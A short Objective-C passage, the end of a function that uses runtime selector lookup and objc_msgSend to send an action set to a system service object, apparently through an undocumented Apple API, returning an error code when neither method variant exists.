    SEL send3 = NSSelectorFromString(@"sendActions:withResult:withError:");
    SEL send2 = NSSelectorFromString(@"sendActions:withResult:");
    if ([service respondsToSelector:send3]) {
        typedef void (*SendFn)(id, SEL, NSSet *, id, id);
        ((SendFn)objc_msgSend)(service, send3, [NSSet setWithObject:action], nil, nil);
    } else if ([service respondsToSelector:send2]) {
        typedef void (*SendFn)(id, SEL, NSSet *, id);
        ((SendFn)objc_msgSend)(service, send2, [NSSet setWithObject:action], nil);
    } else {
        return -6;
    }
    return 0;
}
